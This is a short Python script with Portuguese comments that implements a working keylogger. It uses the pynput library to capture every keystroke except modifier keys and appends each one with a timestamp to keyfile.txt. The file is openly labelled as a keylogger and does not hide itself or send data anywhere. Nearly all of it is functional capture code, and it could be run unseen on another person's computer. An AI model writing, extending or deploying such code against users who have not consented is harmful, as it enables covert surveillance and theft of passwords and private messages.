from pynput import keyboard
from datetime import datetime

IGNORAR = {
    keyboard.Key.shift,
    keyboard.Key.shift_r,
    keyboard.Key.ctrl_l,
    keyboard.Key.ctrl_r,
    keyboard.Key.alt_l,
    keyboard.Key.alt_r,
    keyboard.Key.caps_lock,
    keyboard.Key.cmd
}

def keyPressed(key):
# Verificar primeiro se a tecla deve ser ignorada
    if key in IGNORAR:
        return # Sai da função sem fazer nada

    # Gera o carimbo de data e hora atual
    timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")

    tecla_pressionada = None

    try:
        # Tenta gravar caracteres normais
        if hasattr(key, 'char') and key.char is not None:
            tecla_pressionada = key.char
        else:
            # Mapeamento para teclas especiais
            mapeamento = {
                keyboard.Key.space: " [ESPAÇO] ",
                keyboard.Key.enter: " [ENTER]\n",
                keyboard.Key.tab: "[TAB]\t",
                keyboard.Key.backspace: " [BACKSPACE] ",
                keyboard.Key.esc: " [ESC] "
            }
            tecla_pressionada = mapeamento.get(key, f" [{str(key)}] ")

        # Grava no formato: [DATA HORA] -> TECLA
        if tecla_pressionada is not None:
            with open("keyfile.txt", "a", encoding="utf-8") as logKey:
                logKey.write(f"[{timestamp}] -> {tecla_pressionada}\n")

    except Exception as e:
        print(f"Erro ao gravar tecla: {e}")

if __name__ == "__main__":
    print("KeyLogger iniciado... (Pressione Ctrl + C para parar)")
    with keyboard.Listener(on_press=keyPressed) as listener:
        listener.join()